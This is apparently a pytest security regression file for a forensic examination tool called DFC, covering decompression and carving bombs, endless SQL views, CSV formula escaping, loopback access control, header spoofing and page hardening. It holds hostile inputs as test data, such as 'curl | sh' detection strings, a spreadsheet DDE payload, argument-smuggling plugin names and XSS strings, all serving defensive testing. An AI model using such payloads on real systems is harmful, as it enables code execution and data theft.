"""Files made to break DFC, other accounts of the same PC, and other PCs. Each of these was tried on the version before it was fixed."""
import json
import os
import re
import shutil
import socket
import sqlite3
import struct
import subprocess
import sys
import time
import urllib.error
import urllib.request
from pathlib import Path

import pytest
from fastapi.testclient import TestClient

from dfc import api, carve, datasets, jobs, winplat
from dfc.artifacts import browser, linux, memory
from test_evidence_untouched import add, case, journal

c = TestClient(api.app, base_url="http://127.0.0.1", raise_server_exceptions=False)
BACKEND = Path(api.__file__).parents[1]
linux_only = pytest.mark.skipif(winplat.IS_WINDOWS, reason="Linux behaviour")


class Source:
    """An image in memory that counts what is read from it."""

    def __init__(self, data):
        self.data, self.bytes = data, 0

    def __call__(self, off, n):
        b = self.data[off:off + n]
        self.bytes += len(b)
        return b


# ---------------- evidence that was made to stop the examination ----------------
@pytest.mark.parametrize("gap", [8, 2040])
def test_many_headers_do_not_mean_many_searches(gap):
    """Headers without an end: up to 50 MB were read and searched again for each of them, hours for an image of a few megabytes."""
    src = Source((b"%PDF-1.4" + bytes(gap)) * (4_000_000 // (8 + gap)))
    assert list(carve.carve(src, len(src.data), types=["pdf"])) == []
    assert src.bytes < 20 * len(src.data), f"{src.bytes / len(src.data):.0f} times the image"


def test_carving_ends_when_the_results_outgrow_the_disk(tmp_path, monkeypatch):
    """Headers that share one footer each give a file up to it: 1 MB of evidence can fill any disk with results."""
    img = tmp_path / "ev.dd"
    img.write_bytes((b"\xff\xd8\xff\xe0" + b"\x00" * 508) * 400 + b"\xff\xd9" + bytes(510))
    monkeypatch.setattr(carve, "_output_limit", lambda size, out: 4 * size, raising=False)
    cid = case("bomb")
    eid, _ = add(cid, img)
    j = jobs.wait(c.post("/api/jobs", json={"kind": "carve", "case_id": cid, "params": {"evidence_id": eid, "types": ["jpg"]}}).json()["id"])
    assert j["status"] == "done"
    assert sum(f["size"] for f in j["result"]["files"]) <= 4 * img.stat().st_size
    assert j["result"]["limits"]  # and it says that it stopped


@pytest.mark.parametrize("header", ["00", "0000"])
def test_a_header_of_one_byte_is_refused(tmp_path, header):
    img = tmp_path / "ev.dd"
    img.write_bytes(bytes(4096))
    cid = case()
    eid, _ = add(cid, img)
    j = jobs.wait(c.post("/api/jobs", json={"kind": "carve", "case_id": cid, "params": {
        "evidence_id": eid, "types": [], "custom": [{"name": "x", "header_hex": header, "max": 100}]}}).json()["id"])
    assert j["status"] == ("failed" if header == "00" else "done"), j


def test_a_compressed_journal_entry_cannot_grow_without_end():
    """100 KB of xz in a journal became as large as its maker wanted, all of it in memory."""
    import lzma
    raw = lzma.compress(b"MESSAGE=" + bytes(64 << 20), format=lzma.FORMAT_XZ)
    plain = journal([{"MESSAGE": "x"}])
    data = bytearray(plain[:208])
    obj = struct.pack("<BB6xQ48x", 1, 1, 64 + len(raw)) + raw
    obj += b"\0" * (-len(obj) % 8)
    entry = struct.pack("<BB6xQQQQ16xQ", 3, 0, 80, 1, 1_700_000_000_000_000, 1, 0) + struct.pack("<QQ", 208, 0)
    struct.pack_into("<Q", data, 96, len(obj) + len(entry))
    e = linux.journal_entries(bytes(data) + obj + entry)
    assert len(e) == 1 and len(e[0]["fields"]["MESSAGE"]) <= 1 << 20


def test_a_journal_that_names_one_value_again_and_again(monkeypatch):
    """1 MB in the file, 50 times that in the database."""
    limits, big = [], "y" * (1 << 20)
    one = linux.journal_entries(journal([{"MESSAGE": big, "N": str(i)} for i in range(50)]), limits=limits)
    assert len(one) == 50  # in memory it is there once
    table = linux.shown(one, limits, 32 << 20)
    assert len(table) == 50 and len(table[0]["fields"]["MESSAGE"]) < 3000 and "MB" in limits[-1]  # shortened, but all are there
    assert 0 < len(linux.shown(one, limits, 50_000)) < 50 and "MB" in limits[-1]
    monkeypatch.setattr(linux, "JOURNAL_LIMIT", 10 << 20)
    different = journal([{"MESSAGE": str(i) + big[:1 << 19]} for i in range(40)])
    assert 15 < len(linux.journal_entries(different, limits=limits)) < 25 and "10 MB" in limits[-1]  # what was read until then is kept
    assert len(linux.journal_entries(journal([{"MESSAGE": "a"}, {"MESSAGE": "a"}]))) == 2


def test_a_long_command_line_is_judged_quickly():
    """The pattern for "curl ... | sh" took time with the square of the line: 60,000 characters of "curl " were minutes."""
    t = time.monotonic()
    assert not linux._sus("curl " * 60_000)
    assert time.monotonic() - t < 2
    for s in ("curl http://x/a | sh", "wget -qO- http://x |bash", "CURL http://x | BASH", "echo; curl x | sh"):
        assert linux._sus(s), s
    for s in ("curl http://x/a", "ls | sh curl ", "wget x; ls"):
        assert not linux._sus(s), s


def history(path, extra=""):
    db = sqlite3.connect(path)
    db.executescript("""CREATE TABLE urls(id INTEGER PRIMARY KEY, url, title); CREATE TABLE visits(id INTEGER PRIMARY KEY, url, visit_time, transition);
        CREATE TABLE downloads(id INTEGER PRIMARY KEY, target_path, start_time, total_bytes, state);
        INSERT INTO urls VALUES(1, 'http://a', 'A'); INSERT INTO visits VALUES(1, 1, 13300000000000000, 1);
        INSERT INTO downloads VALUES(1, 'C:/x.exe', 13300000000000000, 5, 1);""" + extra)
    db.commit()
    db.close()
    return path.read_bytes()


ENDLESS = "CREATE VIEW downloads_url_chains AS WITH RECURSIVE x(i) AS (SELECT 1 UNION ALL SELECT i+1 FROM x) SELECT i AS id, 1 AS chain_index, 'u' AS url FROM x;"


def test_a_browser_history_with_an_endless_view(tmp_path):
    """A view instead of a table: the query for the downloads never came back."""
    h = browser.parse_history(history(tmp_path / "History", ENDLESS), "History")
    assert len(h["visits"]) == 1 and [d["target"] for d in h["downloads"]] == ["C:/x.exe"]


def test_a_query_that_takes_too_long_is_stopped(tmp_path, monkeypatch):
    monkeypatch.setattr(browser, "QUERY_SECONDS", .2)
    p, db = browser._open_copy(history(tmp_path / "History", ENDLESS))
    try:
        with pytest.raises(sqlite3.OperationalError, match="interrupted"):
            db.execute("SELECT count(*) FROM downloads_url_chains").fetchone()
    finally:
        db.close()
        os.unlink(p)


def test_formulas_from_the_evidence_are_text_in_the_csv(tmp_path):
    """A file named =HYPERLINK(...) in the evidence ran in the spreadsheet of whoever opened the exported timeline."""
    for s in ("=1+1", "+1", "-1", "@SUM(A1)", "\t=1", " =1", "\r=1"):
        assert api.as_text(s).startswith("'"), s
    for s in ("", None, "a=b", "/etc/passwd", "보고서.docx", "'=1"):
        assert api.as_text(s) == s
    log = tmp_path / "system.journal"
    log.write_bytes(journal([{"MESSAGE": "=cmd|' /C calc'!A0", "SYSLOG_IDENTIFIER": "=evil"}]))
    cid = case("csv")
    eid, _ = add(cid, log)
    assert jobs.wait(c.post("/api/jobs", json={"kind": "artifacts", "case_id": cid, "params": {"evidence_id": eid}}).json()["id"])["status"] == "done"
    import csv
    import io
    rows = list(csv.reader(io.StringIO(c.get(f"/api/cases/{cid}/timeline.csv").text.lstrip("\ufeff"))))
    assert len(rows) > 1 and not [x for r in rows for x in r if x[:1] in "=+@"[:3] and x], rows


@pytest.mark.parametrize("query, status", [("q=", 400), ("q=zz&hex=true", 400), ("q=abc&hex=true", 400), ("q=ab&limit=-1", 200), ("q=ab&start=-5", 200)])
def test_searching_bytes_with_odd_values(tmp_path, query, status):
    img = tmp_path / "ev.dd"
    img.write_bytes(b"abab" * 200)
    eid, _ = add(case(), img)
    assert c.get(f"/api/evidence/{eid}/search_bytes?{query}").status_code == status


@pytest.mark.parametrize("bad", ["--help", "-o/tmp", "windows.pslist;ls", "../x", "windows", ""])
def test_the_name_of_a_memory_plugin_is_not_an_option(tmp_path, bad):
    with pytest.raises(ValueError, match="plugin"):
        memory.vol(tmp_path / "x.mem", bad)


@pytest.mark.parametrize("breaks", ["while it is loaded", "while it is unpacked"])
def test_a_sample_that_did_not_arrive_completely_is_not_used(monkeypatch, tmp_path, breaks):
    """An unpacked sample was written under its own name at once: after a full disk or a power cut, half of it was there for good."""
    import hashlib
    import io
    import lzma
    packed = lzma.compress(b"sample" * 1000)

    class Half(io.BytesIO):
        def read(self, n=-1):
            b = super().read(100)
            if not b and breaks == "while it is loaded":
                raise ConnectionResetError("gone")
            return b
    monkeypatch.setattr(datasets, "root", lambda: tmp_path)
    monkeypatch.setattr(datasets, "path", lambda name: tmp_path / name)
    monkeypatch.setitem(datasets.DATASETS, "x.dat", ("https://example.invalid/x", hashlib.sha256(packed).hexdigest(), ("s", "l", "h"), True))
    monkeypatch.setattr(datasets.urllib.request, "urlopen", lambda *a, **k: Half(packed))
    real = Path.write_bytes

    def full(self, b):
        if breaks == "while it is unpacked":
            real(self, b[:100])
            raise OSError(28, "No space left on device")
        return real(self, b)
    monkeypatch.setattr(Path, "write_bytes", full)
    with pytest.raises(OSError):
        datasets.fetch("x.dat")
    assert list(tmp_path.iterdir()) == []


# ---------------- who may use DFC ----------------
def free_port():
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        return s.getsockname()[1]


@pytest.fixture
def server(tmp_path):
    """`python -m dfc serve` as scripts/run.sh starts it."""
    port, running = free_port(), []
    env = {**os.environ, "DFC_DATA_DIR": str(tmp_path / "data"), "DFC_PORT": str(port)}

    def start(wait=True, **more):
        log = open(tmp_path / f"log{len(running)}", "w+")
        p = subprocess.Popen([sys.executable, "-m", "dfc", "serve"], cwd=BACKEND, env={**env, **more}, stdout=log, stderr=log)
        running.append(p)
        for _ in range(150 if wait else 0):
            if p.poll() is not None:
                break
            try:
                urllib.request.urlopen(f"http://127.0.0.1:{port}/api/labs", timeout=5)
                break
            except urllib.error.HTTPError:
                break
            except OSError:
                time.sleep(.1)
        p.log = Path(log.name)
        return p
    yield start, port, tmp_path / "data"
    for p in running:
        p.terminate()
        p.wait(20)


def test_a_second_dfc_does_not_touch_the_jobs_of_the_first(server):
    """Started twice with one data folder, the second called the running jobs of the first "interrupted" before it noticed that the port was taken."""
    start, _, data = server
    assert start().poll() is None
    db = sqlite3.connect(data / "dfc.sqlite3")
    db.execute("INSERT INTO jobs(kind, params, status, created) VALUES('carve', '{}', 'running', 1)")
    db.commit()
    second = start(wait=False)
    assert second.wait(30) != 0
    assert db.execute("SELECT status FROM jobs").fetchone()[0] == "running"
    db.close()
    assert "이미 켜져" in second.log.read_text(encoding="utf-8", errors="replace")


@pytest.mark.parametrize("host", ["0.0.0.0", "::", "example.com", "0", "::1"])
def test_dfc_is_never_open_to_every_network(server, host):
    """With DFC_HOST=0.0.0.0 anybody in the network read the cases without a password: a forged Host header was enough."""
    start, _, _ = server
    p = start(wait=False, DFC_HOST=host)
    try:
        assert p.wait(20) != 0
    except subprocess.TimeoutExpired:
        pytest.fail("it runs")
    assert "DFC_HOST" in p.log.read_text(encoding="utf-8", errors="replace")


def opened(p, port):
    """As whoever started DFC opens it: on Windows with the address that it printed."""
    web = urllib.request.build_opener(urllib.request.ProxyHandler({}), urllib.request.HTTPCookieProcessor())
    if winplat.IS_WINDOWS:
        key = re.search(r"\?key=(\S+)", p.log.read_text(encoding="utf-8", errors="replace"))[1]
        try:
            web.open(f"http://127.0.0.1:{port}/?key={key}", timeout=5)
        except urllib.error.HTTPError as x:  # no user interface built: the key was accepted all the same
            assert x.code == 404
    return web


def test_the_account_that_started_dfc_gets_in(server):
    start, port, _ = server
    for host in ("127.0.0.1", "localhost"):
        p = start(DFC_HOST=host)
        assert opened(p, port).open(f"http://127.0.0.1:{port}/api/cases", timeout=5).status == 200, p.log.read_text(encoding="utf-8")
        p.terminate()
        p.wait(20)


def test_the_sender_of_a_request_cannot_be_made_up(server):
    """With "X-Forwarded-For: 8.8.8.8" another account of this PC got all cases: uvicorn believes that line when it comes from this PC, and
    addresses that do not begin with 127 were not asked about."""
    start, port, _ = server
    p = start()
    r = urllib.request.Request(f"http://127.0.0.1:{port}/api/cases", headers={"X-Forwarded-For": "8.8.8.8", "X-Forwarded-Proto": "https"})
    assert opened(p, port).open(r, timeout=5).status == 200
    p.terminate()
    p.wait(20)
    log = p.log.read_text(encoding="utf-8", errors="replace")
    assert "/api/cases" in log and "8.8.8.8" not in log


def test_starting_dfc_deletes_nothing_of_the_user(server):
    """The folder for temporary copies is emptied at every start. It was called "tmp": in a data folder that is also a folder of the user, evidence
    in <data>/tmp was gone."""
    start, _, data = server
    mine = [data / "tmp" / "evidence.dd", data / "temp" / "note.txt", data / "my case" / "disk.img"]
    for f in mine:
        f.parent.mkdir(parents=True)
        f.write_bytes(b"mine")
    assert start().poll() is None
    assert all(f.read_bytes() == b"mine" for f in mine)


def own_address():
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:  # nothing is sent
            s.connect(("192.0.2.1", 9))
            a = s.getsockname()[0]
        return None if a.startswith("127.") else a
    except OSError:
        return None


@pytest.mark.skipif(not own_address(), reason="no address but 127.0.0.1")
def test_an_address_others_can_reach_needs_the_key(server):
    start, port, _ = server
    host = own_address()
    p = start(wait=False, DFC_HOST=host)
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}), urllib.request.HTTPCookieProcessor())
    for _ in range(150):
        try:
            opener.open(f"http://{host}:{port}/api/cases", timeout=5)
            pytest.fail("open without a key")
        except urllib.error.HTTPError as x:
            assert x.code == 401
            break
        except OSError:
            assert p.poll() is None, p.log.read_text()
            time.sleep(.1)
    key = re.search(r"\?key=(\S+)", p.log.read_text(encoding="utf-8"))[1]
    try:
        opener.open(f"http://{host}:{port}/?key={key}", timeout=5)
    except urllib.error.HTTPError as x:  # no user interface built: the key was accepted all the same
        assert x.code == 404
    assert opener.open(f"http://{host}:{port}/api/cases", timeout=5).status == 200


@linux_only
def test_another_account_of_this_pc_gets_nothing(server):
    """127.0.0.1 belongs to every account of the PC. Any of them could read all cases, and through DFC every file of its user."""
    if os.geteuid() != 0 or not shutil.which("setpriv"):
        pytest.skip("needs root, to become somebody else")
    start, port, _ = server
    code = ("import http.client as h, json, sys\nfrom_, headers = json.loads(sys.argv[1])\n"
            "c = h.HTTPConnection('127.0.0.1', %d, timeout=5, source_address=from_ and (from_, 0))\n"
            "c.request('GET', '/api/cases', headers=headers)\nprint(c.getresponse().status)" % port)
    start()

    def ask(uid, source=None, **headers):
        r = subprocess.run(["setpriv", f"--reuid={uid}", f"--regid={uid}", "--clear-groups", "/usr/bin/python3", "-I", "-c", code,
                            json.dumps([source, headers])], capture_output=True, text=True, cwd="/")
        return r.stdout.strip() or r.stderr
    assert ask(65534) == "403"
    assert ask(0) == "200"
    for made_up in ("8.8.8.8", "127.0.0.1", "testclient", "::1"):
        assert ask(65534, **{"X-Forwarded-For": made_up, "Forwarded": f"for={made_up}", "X-Real-IP": made_up}) == "403", made_up
    for source in filter(None, ("127.0.0.7", own_address())):  # from another address of the same PC
        assert ask(65534, source) == "403" and ask(0, source) == "200", source


@linux_only
def test_whose_connection_it_is(monkeypatch):
    from dfc import peer
    with socket.create_server(("127.0.0.1", 0)) as s, socket.create_connection(s.getsockname()) as mine:
        there, at = s.accept()[0], s.getsockname()
        me = mine.getsockname()
        assert peer.may_use(me, at)
        assert os.geteuid() == 0 or not peer.may_use(me, at, own=os.geteuid() + 1)
        monkeypatch.setattr(peer, "_ask_kernel", lambda *a: (_ for _ in ()).throw(OSError(1, "not allowed")))  # a system without this question
        assert peer.may_use(me, at)
        assert os.geteuid() == 0 or not peer.may_use(me, at, own=os.geteuid() + 1)
        there.close()
    for nobody in (("127.0.0.1", 1), ("8.8.8.8", 443), ("::1", 1), ("somebody", 1), None):  # nobody is there: it cannot be told whose it was
        assert not peer.may_use(nobody, at), nobody
    for source in filter(None, ("127.0.0.7", own_address())):  # 127.0.0.1 can be reached from every address of the PC
        with socket.create_server(("127.0.0.1", 0)) as s, socket.create_connection(s.getsockname(), source_address=(source, 0)) as mine:
            there, at = s.accept()[0], s.getsockname()
            assert peer.may_use(mine.getsockname(), at), source
            assert os.geteuid() == 0 or not peer.may_use(mine.getsockname(), at, own=os.geteuid() + 1), source
            there.close()


# ---------------- the page in the browser ----------------
def test_the_page_runs_no_foreign_script_and_loads_nothing_from_elsewhere(tmp_path):
    for path in ("/api/cases", "/", "/api/no-such-thing", "/api/system"):
        h = c.get(path).headers
        policy = dict(x.strip().split(" ", 1) for x in h["content-security-policy"].split(";"))
        assert policy["default-src"] == "'self'" and "script-src" not in policy and policy["frame-ancestors"] == "'self'", path
        assert h["x-content-type-options"] == "nosniff" and h["referrer-policy"] == "same-origin"
    assert c.get("/api/cases").headers["cache-control"] == "no-store"
    out = api.config.DATA_DIR / "cases" / "x.html"
    out.parent.mkdir(parents=True, exist_ok=True)
    out.write_text("<script>alert(1)</script>")
    assert c.get("/api/files", params={"path": str(out)}).headers["content-security-policy"].startswith("sandbox")  # as before


def test_the_page_about_the_interface_is_not_loaded_from_a_foreign_server():
    """/docs of FastAPI takes its script from a public server and runs it in the address that can read every case."""
    for path in ("/docs", "/redoc"):
        assert "cdn" not in c.get(path).text, path
    assert c.get("/openapi.json").status_code == 200


@pytest.mark.parametrize("site, status", [("cross-site", 403), ("same-site", 403), ("same-origin", 200), ("none", 200), (None, 200)])
def test_a_web_page_cannot_make_dfc_work(site, status):
    """<img src="http://127.0.0.1:8760/api/evidence/1/network"> on any page started an analysis."""
    assert c.get("/api/cases", headers={"Sec-Fetch-Site": site} if site else {}).status_code == status


def test_the_report_shows_names_from_the_evidence_as_text(tmp_path):
    cid = case("<script>alert('case')</script>")
    img = tmp_path / "<img src=x onerror=alert(1)>.dd" if not winplat.IS_WINDOWS else tmp_path / "a&b.dd"
    img.write_bytes(b"x" * 600)
    add(cid, img)
    c.post(f"/api/cases/{cid}/notes", json={"kind": "note", "body": "<b>note</b>"})
    html = c.get(f"/api/cases/{cid}/report.html").text
    assert not re.search(r"<script|<img|<b>note", html) and "&lt;script&gt;" in html
